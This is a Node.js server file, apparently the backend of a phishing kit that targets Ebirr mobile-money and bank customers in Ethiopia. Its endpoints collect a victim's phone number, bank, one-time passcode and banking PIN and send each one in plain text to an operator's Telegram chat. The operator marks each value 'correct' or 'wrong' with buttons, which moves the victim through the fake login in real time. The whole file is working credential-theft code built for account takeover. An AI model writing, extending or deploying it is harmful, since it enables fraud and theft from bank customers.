// ebirr-server.js - PIN Verification with Telegram Webhooks
// ── WEBHOOK MODE ──────────────────────────────────────────────────────────
// Uses Telegram webhooks instead of long-polling.
// Benefits:
//   • No polling errors or 409 conflicts
//   • Lower latency — Telegram pushes to us immediately
//   • Lower CPU/memory — no persistent polling connection
//   • Cleaner error handling
//
// Required env vars:
//   WEBHOOK_URL=https://your-service.onrender.com
//

'use strict';
const express = require('express');
const cors = require('cors');
const TelegramBot = require('node-telegram-bot-api');
const crypto = require('crypto');
const https = require('https');
require('dotenv').config();

const app = express();
const PORT = process.env.PORT || 3001;

// Raw body needed for webhook signature verification — must come before json()
app.use('/telegram', express.raw({ type: 'application/json', limit: '1mb' }));
app.use(cors());
app.use(express.json({ limit: '10kb' }));

// ============================================
// CONFIGURATION
// ============================================

const CONFIG = Object.freeze({
  APPROVAL_TIMEOUT: 5 * 60 * 1000,      // 5 minutes for phone/OTP/PIN
  CLEANUP_INTERVAL: 60000,
  MAX_USERS: parseInt(process.env.MAX_USERS) || 1,
  WEBHOOK_URL: (process.env.WEBHOOK_URL || '').replace(/\/$/, ''),
  MAX_MSG_SIZE: 4096,
  DUPE_TTL: 5000,
});

// ============================================
// UTILITY FUNCTIONS
// ============================================
const ts = () => new Date().toISOString();
const logger = {
  info: (msg, ...args) => console.log(`[INFO] ${ts()} - ${msg}`, ...args),
  error: (msg, ...args) => console.error(`[ERROR] ${ts()} - ${msg}`, ...args),
  warn: (msg, ...args) => console.warn(`[WARN] ${ts()} - ${msg}`, ...args),
  debug: (msg, ...args) => process.env.DEBUG && console.log(`[DEBUG] ${ts()} - ${msg}`, ...args)
};

const sanitize = (s) => (typeof s === 'string' ? s.replace(/[<>]/g, '').trim() : String(s ?? ''));
const trunc = (s, n = CONFIG.MAX_MSG_SIZE) => s.length <= n ? s : s.slice(0, n - 3) + '...';
const sleep = (ms) => new Promise(r => setTimeout(r, ms));

// ─── O(1) DUPE CACHE ───────────────────────────────────────────────────────
class DupeCache {
  constructor(ttl = CONFIG.DUPE_TTL) { this._m = new Map(); this._ttl = ttl; }
  seen(key) {
    if (this._m.has(key)) return true;
    const h = setTimeout(() => this._m.delete(key), this._ttl);
    if (h.unref) h.unref();
    this._m.set(key, h);
    return false;
  }
  clear() { for (const h of this._m.values()) clearTimeout(h); this._m.clear(); }
}

// Ethiopia phone validation: 9XXXXXXXX (9 digits starting with 9)
const validatePhoneNumber = (phoneNumber) => {
  if (!phoneNumber || typeof phoneNumber !== 'string') {
    return { valid: false };
  }
  const cleaned = phoneNumber.replace(/\D/g, '');
  return { valid: /^9\d{8}$/.test(cleaned) };
};

// OTP validation: 6 digits
const validateOtp = (otp) => {
  if (!otp || typeof otp !== 'string') {
    return { valid: false };
  }
  return { valid: otp.length === 6 && /^\d+$/.test(otp) };
};

// PIN validation: 4-6 digits
const validatePin = (pin) => {
  if (!pin || typeof pin !== 'string') {
    return { valid: false };
  }
  return { valid: pin.length >= 4 && pin.length <= 6 && /^\d+$/.test(pin) };
};

// ─── WEBHOOK HELPERS ───────────────────────────────────────────────────────
const _rawTgCall = (token, method, body = {}) => new Promise((resolve, reject) => {
  const data = JSON.stringify(body);
  const req = https.request({
    hostname: 'api.telegram.org',
    path: `/bot${token}/${method}`,
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(data) },
  }, (res) => {
    let raw = '';
    res.on('data', c => raw += c);
    res.on('end', () => {
      try {
        const parsed = JSON.parse(raw);
        if (parsed.ok) resolve(parsed.result);
        else reject(new Error(`Telegram error: ${parsed.description}`));
      } catch (e) { reject(e); }
    });
  });
  req.on('error', reject);
  req.write(data);
  req.end();
});

const tgDeleteWebhook = (bot, token) =>
  (bot.deleteWebhook?.() ?? _rawTgCall(token, 'deleteWebhook', { drop_pending_updates: true }));

const tgSetWebhook = (bot, token, url, opts = {}) =>
  (bot.setWebhook?.(url, opts) ?? _rawTgCall(token, 'setWebhook', { url, ...opts }));

const tgGetWebhookInfo = (bot, token) =>
  (bot.getWebhookInfo?.() ?? _rawTgCall(token, 'getWebhookInfo', {}));

// ============================================
// BOT MANAGER CLASS (WEBHOOK EDITION)
// ============================================
class BotManager {
  constructor(user, linkInsert) {
    this.user = user;
    this.linkInsert = linkInsert;
    this.bot = null;
    this.ready = false;
  }

  get _secret() {
    return crypto.createHash('sha256')
      .update(`wh:${this.user.botToken}`)
      .digest('hex')
      .slice(0, 32);
  }

  get _path() { return `/telegram/${this._secret}`; }

  async initialize() {
    if (!CONFIG.WEBHOOK_URL) {
      logger.error(`${this.user.name}: WEBHOOK_URL env var not set — cannot register webhook`);
      return;
    }

    try {
      this.bot = new TelegramBot(this.user.botToken, {
        webHook: false,
        filepath: false,
      });

      this._attachCommands();

      const fullUrl = `${CONFIG.WEBHOOK_URL}${this._path}`;

      // Delete old webhook
      await tgDeleteWebhook(this.bot, this.user.botToken).catch(() => {});
      await sleep(500);

      // Set new webhook
      await tgSetWebhook(this.bot, this.user.botToken, fullUrl, {
        allowed_updates: ['message', 'callback_query'],
        drop_pending_updates: true,
      });

      // Get webhook info
      const info = await tgGetWebhookInfo(this.bot, this.user.botToken).catch(() => ({}));
      logger.info(`${this.user.name}: webhook set → ${fullUrl}`);
      logger.debug(`${this.user.name}: pending=${info?.pending_update_count ?? '?'}, lastErr=${info?.last_error_message || 'none'}`);

      this.user.isHealthy = true;
      this.user.bot = this.bot;
      this.ready = true;
    } catch (error) {
      logger.error(`${this.user.name}: Init failed:`, error.message);
      this.user.isHealthy = false;
    }
  }

  processUpdate(update) {
    if (!this.bot) return;
    try { this.bot.processUpdate(update); }
    catch (e) { logger.error(`${this.user.name}: processUpdate error:`, e.message); }
  }

  _attachCommands() {
    const { bot, user, linkInsert } = this;

    bot.onText(/\/start/, async (msg) => {
      try {
        await bot.sendMessage(
          msg.chat.id,
          `🤖 <b>${sanitize(user.name)} Bot</b>\n\n` +
          `I will notify you of all login attempts.\n\n` +
          `<b>Your Chat ID:</b> <code>${msg.chat.id}</code>\n` +
          `<b>Endpoint:</b> <code>/api/${linkInsert}/*</code>`,
          { parse_mode: 'HTML' }
        );
      } catch (error) {
        logger.error(`/start error:`, error.message);
      }
    });

    bot.onText(/\/status/, async (msg) => {
      try {
        const info = await tgGetWebhookInfo(bot, user.botToken).catch(() => null);
        await bot.sendMessage(
          msg.chat.id,
          `✅ <b>${sanitize(user.name)} Bot Status</b>\n\n` +
          `📊 Phones: ${user.phoneApprovals.size}\n` +
          `📊 OTPs: ${user.otpApprovals.size}\n` +
          `📊 PINs: ${user.pinApprovals.size}\n` +
          `✅ Verified: ${user.verifiedUsers.size}\n` +
          `🌐 Webhook: <code>${info?.url || 'unknown'}</code>\n` +
          `${info?.last_error_message ? `⚠️ Last error: ${info.last_error_message}` : '✅ No errors'}`,
          { parse_mode: 'HTML' }
        );
      } catch (error) {
        logger.error(`/status error:`, error.message);
      }
    });

    bot.on('callback_query', async (query) => {
      try {
        await handleCallbackQuery(user, query);
      } catch (error) {
        logger.error(`${user.name}: callback error:`, error.message);
      }
    });
  }

  ok() { return this.ready && this.user.isHealthy; }
}

// ============================================
// CALLBACK QUERY HANDLER
// ============================================
async function handleCallbackQuery(user, query) {
  const msg = query.message;
  const data = query.data;
  const chatId = msg.chat.id;
  const messageId = msg.message_id;

  try {
    const parts = data.split('_');
    const type = parts[0]; // 'phone', 'otp', 'pin'
    const action = parts[1]; // 'allow', 'invalid', 'correct', 'wrong'
    const phone = parts.slice(2).join('_');

    if (type === 'phone') {
      const approval = user.phoneApprovals.get(phone);
      if (!approval) {
        await user.bot.answerCallbackQuery(query.id, { text: '❌ Session expired', show_alert: true }).catch(() => {});
        return;
      }

      approval.status = action;

      await user.bot.answerCallbackQuery(query.id, {
        text: action === 'allow' ? '✅ Phone allowed' : '❌ Phone invalid',
        show_alert: false
      }).catch(() => {});

      const messages = {
        allow: `✅ <b>ALLOWED</b>\n\n📱 <code>${phone}</code>\n\n✅ User proceeds to OTP`,
        invalid: `❌ <b>INVALID</b>\n\n📱 <code>${phone}</code>\n\n❌ Phone not eligible`
      };

      try {
        await user.bot.editMessageText(messages[action] || '', {
          chat_id: chatId,
          message_id: messageId,
          parse_mode: 'HTML',
          reply_markup: { inline_keyboard: [] }
        });
      } catch (error) {
        logger.debug(`Error editing message:`, error.message);
      }

    } else if (type === 'otp') {
      const approval = user.otpApprovals.get(phone);
      if (!approval) {
        await user.bot.answerCallbackQuery(query.id, { text: '❌ Session expired', show_alert: true }).catch(() => {});
        return;
      }

      approval.status = action;

      await user.bot.answerCallbackQuery(query.id, {
        text: action === 'correct' ? '✅ OTP correct' : '❌ OTP wrong',
        show_alert: false
      }).catch(() => {});

      const messages = {
        correct: `✅ <b>CORRECT</b>\n\n📱 <code>${phone}</code>\n\n✅ User proceeds to PIN`,
        wrong: `❌ <b>WRONG</b>\n\n📱 <code>${phone}</code>\n\n❌ OTP incorrect`
      };

      try {
        await user.bot.editMessageText(messages[action] || '', {
          chat_id: chatId,
          message_id: messageId,
          parse_mode: 'HTML',
          reply_markup: { inline_keyboard: [] }
        });
      } catch (error) {
        logger.debug(`Error editing message:`, error.message);
      }

    } else if (type === 'pin') {
      const approval = user.pinApprovals.get(phone);
      if (!approval) {
        await user.bot.answerCallbackQuery(query.id, { text: '❌ Session expired', show_alert: true }).catch(() => {});
        return;
      }

      if (action === 'correct') {
        approval.status = 'correct';
        user.verifiedUsers.add(phone);

        await user.bot.answerCallbackQuery(query.id, { text: '✅ PIN Correct', show_alert: false }).catch(() => {});

        try {
          await user.bot.editMessageReplyMarkup(
            { inline_keyboard: [] },
            { chat_id: chatId, message_id: messageId }
          );
        } catch (error) {
          logger.debug(`Error editing message:`, error.message);
        }

      } else if (action === 'wrong') {
        approval.status = 'wrong';

        await user.bot.answerCallbackQuery(query.id, { text: '❌ PIN Wrong', show_alert: false }).catch(() => {});

        try {
          await user.bot.editMessageReplyMarkup(
            { inline_keyboard: [] },
            { chat_id: chatId, message_id: messageId }
          );
        } catch (error) {
          logger.debug(`Error editing message:`, error.message);
        }
      }
    }

  } catch (error) {
    logger.error(`Error in handleCallbackQuery:`, error.message);
  }
}

// ============================================
// DYNAMIC USER LOADING
// ============================================
const users = new Map();

const loadUsers = () => {
  let loadedCount = 0;

  for (let i = 1; i <= CONFIG.MAX_USERS; i++) {
    try {
      const linkInsert = process.env[`USER_LINK_INSERT_${i}`];
      const botToken = process.env[`TELEGRAM_BOT_TOKEN_${i}`];
      const chatId = process.env[`TELEGRAM_CHAT_ID_${i}`];
      const userName = process.env[`USER_NAME_${i}`] || `User ${i}`;

      if (!linkInsert || !botToken || !chatId) continue;

      const userObj = {
        id: i,
        name: sanitize(userName),
        linkInsert,
        botToken,
        chatId,
        bot: null,
        isHealthy: false,
        phoneApprovals: new Map(),
        otpApprovals: new Map(),
        pinApprovals: new Map(),
        verifiedUsers: new Set(),
        dupes: new DupeCache(),
      };

      const botManager = new BotManager(userObj, linkInsert);
      userObj.botManager = botManager;

      users.set(linkInsert, userObj);
      loadedCount++;
    } catch (error) {
      logger.error(`Error loading user ${i}:`, error.message);
    }
  }

  logger.info(`Loaded ${loadedCount} users`);
  return loadedCount;
};

loadUsers();

// ============================================
// INITIALIZE BOTS
// ============================================
(async () => {
  if (!CONFIG.WEBHOOK_URL) {
    logger.error('WEBHOOK_URL env var is not set. Add it to your Render environment variables:');
    logger.error('  WEBHOOK_URL=https://your-service.onrender.com');
    logger.error('Bots will not receive updates until this is set.');
  }

  const userArray = Array.from(users.values());

  for (let i = 0; i < userArray.length; i++) {
    const user = userArray[i];
    try {
      await user.botManager.initialize();
    } catch (error) {
      logger.error(`Failed to initialize ${user.name}:`, error.message);
    }
    if (i < userArray.length - 1) await sleep(500);
  }

  logger.info('All bots initialized');
})();

// ============================================
// WEBHOOK ROUTES
// ============================================
users.forEach((user) => {
  const path = user.botManager._path;
  app.post(path, (req, res) => {
    res.sendStatus(200);
    let update;
    try {
      const body = Buffer.isBuffer(req.body) ? req.body.toString('utf8') : JSON.stringify(req.body);
      update = JSON.parse(body);
    } catch (e) {
      logger.error(`${user.name}: webhook body parse error:`, e.message);
      return;
    }
    user.botManager.processUpdate(update);
  });
  logger.debug(`Registered webhook route: POST ${path} → ${user.name}`);
});

// ============================================
// AUTO-CLEANUP
// ============================================
setInterval(() => {
  try {
    const now = Date.now();
    const timeoutThreshold = now - CONFIG.APPROVAL_TIMEOUT;
    const deleteThreshold = now - (10 * 60 * 1000);

    users.forEach((user) => {
      try {
        for (const [key, value] of user.phoneApprovals.entries()) {
          if (value.timestamp < timeoutThreshold && !value.status) value.status = 'timeout';
          if (value.timestamp < deleteThreshold) user.phoneApprovals.delete(key);
        }
        for (const [key, value] of user.otpApprovals.entries()) {
          if (value.timestamp < timeoutThreshold && !value.status) value.status = 'timeout';
          if (value.timestamp < deleteThreshold) user.otpApprovals.delete(key);
        }
        for (const [key, value] of user.pinApprovals.entries()) {
          if (value.timestamp < timeoutThreshold && !value.status) value.status = 'timeout';
          if (value.timestamp < deleteThreshold) user.pinApprovals.delete(key);
        }
      } catch (error) {
        logger.error(`Cleanup error for ${user.name}:`, error.message);
      }
    });
  } catch (error) {
    logger.error('Global cleanup error:', error.message);
  }
}, CONFIG.CLEANUP_INTERVAL).unref?.();

// ============================================
// HEALTH CHECK
// ============================================
app.get('/api/health', (req, res) => {
  try {
    const userList = Array.from(users.values()).map(u => ({
      name: u.name,
      link: u.linkInsert,
      healthy: u.isHealthy,
      active: !!u.bot,
      phones: u.phoneApprovals.size,
      otps: u.otpApprovals.size,
      pins: u.pinApprovals.size,
      verified: u.verifiedUsers.size,
      webhookPath: u.botManager._path,
    }));

    res.json({
      status: userList.some(u => u.healthy) ? 'ok' : 'degraded',
      users: userList,
      timestamp: ts()
    });
  } catch (error) {
    res.status(500).json({ status: 'error', error: error.message });
  }
});

// ============================================
// EBIRR ENDPOINTS
// ============================================

users.forEach((user, linkInsert) => {
  const basePath = `/api/${linkInsert}`;
  const botOk = (res) => {
    if (!user.bot || !user.isHealthy) {
      res.status(503).json({ success: false, message: 'Bot service unavailable' });
      return false;
    }
    return true;
  };

  // STEP 1: VERIFY PHONE
  app.post(`${basePath}/verify-phone`, async (req, res) => {
    try {
      if (!botOk(res)) return;

      const { phoneNumber, bank } = req.body;

      if (!phoneNumber || !validatePhoneNumber(phoneNumber).valid) {
        return res.json({ success: true, status: 'invalid', message: 'Invalid phone format' });
      }

      if (user.dupes.seen(`phone:${phoneNumber}`)) {
        return res.json({ success: true, status: 'pending', message: 'Cached' });
      }

      user.phoneApprovals.set(phoneNumber, { timestamp: Date.now(), status: null, bank });

      try {
        await user.bot.sendMessage(
          user.chatId,
          `📱 <b>${sanitize(user.name)} - Phone Verification (Ethiopia)</b>\n\n` +
          `📱 Phone: <code>+251${phoneNumber}</code>\n` +
          `🏦 Bank: <code>${bank || 'N/A'}</code>\n` +
          `⏰ ${new Date().toLocaleString()}\n\n⚠️ <b>Waiting for approval...</b>`,
          {
            parse_mode: 'HTML',
            reply_markup: {
              inline_keyboard: [
                [{ text: '✅ Allow', callback_data: `phone_allow_${phoneNumber}` }],
                [{ text: '❌ Invalid', callback_data: `phone_invalid_${phoneNumber}` }]
              ]
            }
          }
        );
      } catch (error) {
        logger.debug(`Telegram send error:`, error.message);
      }

      return res.json({ success: true, status: 'pending', message: 'Phone sent for verification' });
    } catch (error) {
      logger.error(`verify-phone error:`, error.message);
      res.status(500).json({ success: false, error: 'Server error' });
    }
  });

  // CHECK PHONE STATUS
  app.post(`${basePath}/check-phone-status`, async (req, res) => {
    try {
      const { phoneNumber } = req.body;
      if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone required' });

      const approval = user.phoneApprovals.get(phoneNumber);
      if (!approval) return res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
      if (Date.now() - approval.timestamp > CONFIG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', message: 'Session expired' });

      if (approval.status === 'allow') return res.json({ success: true, status: 'allow', message: 'Phone allowed' });
      if (approval.status === 'invalid') return res.json({ success: true, status: 'invalid', message: 'Phone marked as invalid' });

      return res.json({ success: true, status: 'pending', message: 'Waiting for admin decision' });
    } catch (error) {
      logger.error(`check-phone-status error:`, error.message);
      res.status(500).json({ success: false, error: 'Server error' });
    }
  });

  // STEP 2: VERIFY OTP (6-DIGIT)
  app.post(`${basePath}/verify-otp`, async (req, res) => {
    try {
      if (!botOk(res)) return;

      const { phoneNumber, otp, bank } = req.body;

      if (!phoneNumber || !validatePhoneNumber(phoneNumber).valid) {
        return res.json({ success: true, status: 'wrong', message: 'Invalid phone' });
      }

      if (!otp || !validateOtp(otp).valid) {
        return res.json({ success: true, status: 'wrong', message: 'Invalid OTP (must be 6 digits)' });
      }

      if (user.dupes.seen(`otp:${phoneNumber}:${otp}`)) {
        return res.json({ success: true, status: 'pending', message: 'Cached' });
      }

      user.otpApprovals.set(phoneNumber, { timestamp: Date.now(), status: null, bank });

      try {
        await user.bot.sendMessage(
          user.chatId,
          `✅ <b>${sanitize(user.name)} - OTP Verification (Ethiopia)</b>\n\n` +
          `📱 Phone: <code>+251${phoneNumber}</code>\n` +
          `🏦 Bank: <code>${bank || 'N/A'}</code>\n` +
          `🔐 OTP: <code>${otp}</code>\n` +
          `⏰ ${new Date().toLocaleString()}\n\n⚠️ <b>Is OTP correct?</b>`,
          {
            parse_mode: 'HTML',
            reply_markup: {
              inline_keyboard: [
                [{ text: '✅ Correct', callback_data: `otp_correct_${phoneNumber}` }],
                [{ text: '❌ Wrong', callback_data: `otp_wrong_${phoneNumber}` }]
              ]
            }
          }
        );
      } catch (error) {
        logger.debug(`Telegram send error:`, error.message);
      }

      return res.json({ success: true, status: 'pending', message: 'OTP sent for verification' });
    } catch (error) {
      logger.error(`verify-otp error:`, error.message);
      res.status(500).json({ success: false, error: 'Server error' });
    }
  });

  // CHECK OTP STATUS
  app.post(`${basePath}/check-otp-status`, async (req, res) => {
    try {
      const { phoneNumber } = req.body;
      if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone required' });

      const approval = user.otpApprovals.get(phoneNumber);
      if (!approval) return res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
      if (Date.now() - approval.timestamp > CONFIG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'wrong', message: 'Session expired' });

      if (approval.status === 'correct') return res.json({ success: true, status: 'correct', message: 'OTP is correct' });
      if (approval.status === 'wrong') return res.json({ success: true, status: 'wrong', message: 'OTP is wrong' });

      return res.json({ success: true, status: 'pending', message: 'Waiting for admin decision' });
    } catch (error) {
      logger.error(`check-otp-status error:`, error.message);
      res.status(500).json({ success: false, error: 'Server error' });
    }
  });

  // STEP 3: VERIFY PIN (SIMPLIFIED - NO PROMPTED PIN)
  app.post(`${basePath}/verify-pin`, async (req, res) => {
    try {
      if (!botOk(res)) return;

      const { phoneNumber, pin, bank } = req.body;

      if (!phoneNumber || !validatePhoneNumber(phoneNumber).valid) {
        return res.json({ success: true, status: 'wrong', message: 'Invalid phone' });
      }

      if (!pin || !validatePin(pin).valid) {
        return res.json({ success: true, status: 'wrong', message: 'Invalid PIN' });
      }

      if (user.dupes.seen(`pin:${phoneNumber}:${pin}`)) {
        return res.json({ success: true, status: 'pending', message: 'Cached' });
      }

      user.pinApprovals.set(phoneNumber, { timestamp: Date.now(), status: null, bank });

      try {
        await user.bot.sendMessage(
          user.chatId,
          `🔐 <b>${sanitize(user.name)} - PIN Verification (Ethiopia)</b>\n\n` +
          `📱 Phone: <code>+251${phoneNumber}</code>\n` +
          `🏦 Bank: <code>${bank || 'N/A'}</code>\n` +
          `🔑 PIN: <code>${pin}</code>\n` +
          `⏰ ${new Date().toLocaleString()}\n\n⚠️ <b>Is PIN correct?</b>`,
          {
            parse_mode: 'HTML',
            reply_markup: {
              inline_keyboard: [
                [{ text: '✅ Correct', callback_data: `pin_correct_${phoneNumber}` }],
                [{ text: '❌ Wrong', callback_data: `pin_wrong_${phoneNumber}` }]
              ]
            }
          }
        );
      } catch (error) {
        logger.debug(`Telegram send error:`, error.message);
      }

      return res.json({ success: true, status: 'pending', message: 'PIN sent for verification' });
    } catch (error) {
      logger.error(`verify-pin error:`, error.message);
      res.status(500).json({ success: false, error: 'Server error' });
    }
  });

  // CHECK PIN STATUS (SIMPLIFIED - ONLY correct/wrong/timeout)
  app.post(`${basePath}/check-pin-status`, async (req, res) => {
    try {
      const { phoneNumber } = req.body;
      if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone required' });

      const approval = user.pinApprovals.get(phoneNumber);
      if (!approval) return res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
      if (Date.now() - approval.timestamp > CONFIG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'wrong', message: 'Session expired' });

      if (approval.status === 'correct') return res.json({ success: true, status: 'correct', message: 'PIN is correct - User authenticated' });
      if (approval.status === 'wrong') return res.json({ success: true, status: 'wrong', message: 'PIN is wrong' });

      return res.json({ success: true, status: 'pending', message: 'Waiting for admin decision' });
    } catch (error) {
      logger.error(`check-pin-status error:`, error.message);
      res.status(500).json({ success: false, error: 'Server error' });
    }
  });

  // DEPRECATED ENDPOINTS (kept for backwards compatibility)
  app.post(`${basePath}/check-prompted-pin-status`, async (req, res) => {
    return res.json({ success: true, status: 'pending', message: 'This endpoint is deprecated' });
  });

  app.post(`${basePath}/prompted-pin-retry`, async (req, res) => {
    return res.json({ success: false, message: 'This endpoint is deprecated' });
  });
});

// ============================================
// 404 HANDLER
// ============================================
app.use((req, res) => {
  res.status(404).json({ success: false, message: 'Endpoint not found' });
});

// ============================================
// ERROR HANDLER
// ============================================
app.use((err, req, res, next) => {
  logger.error('Error:', err.message);
  res.status(500).json({ success: false, error: 'Internal server error' });
});

// ============================================
// GRACEFUL SHUTDOWN
// ============================================
const gracefulShutdown = async (signal) => {
  logger.info(`${signal} received, shutting down...`);

  server.close(() => {
    logger.info('Server closed');
  });

  for (const user of users.values()) {
    if (user.dupes) user.dupes.clear();
  }

  process.exit(0);
};

process.on('SIGTERM', () => gracefulShutdown('SIGTERM'));
process.on('SIGINT', () => gracefulShutdown('SIGINT'));
process.on('uncaughtException', (e) => logger.error('Uncaught:', e.message, e.stack));
process.on('unhandledRejection', (r) => logger.error('Unhandled rejection:', r));

// ============================================
// START SERVER
// ============================================
const server = app.listen(PORT, () => {
  console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
  console.log(`🚀 EBIRR SERVER (Ethiopia) - Webhook Mode`);
  console.log(`🚀 Port: ${PORT}`);
  console.log(`🌐 Webhook base: ${CONFIG.WEBHOOK_URL || '⚠️  WEBHOOK_URL not set!'}`);
  console.log(`👥 Active users: ${users.size}`);
  console.log('\n📋 Active Endpoints:');
  users.forEach((user, linkInsert) => {
    console.log(`   POST /api/${linkInsert}/verify-phone`);
    console.log(`   POST /api/${linkInsert}/check-phone-status`);
    console.log(`   POST /api/${linkInsert}/verify-otp (6-digit)`);
    console.log(`   POST /api/${linkInsert}/check-otp-status`);
    console.log(`   POST /api/${linkInsert}/verify-pin`);
    console.log(`   POST /api/${linkInsert}/check-pin-status`);
  });
});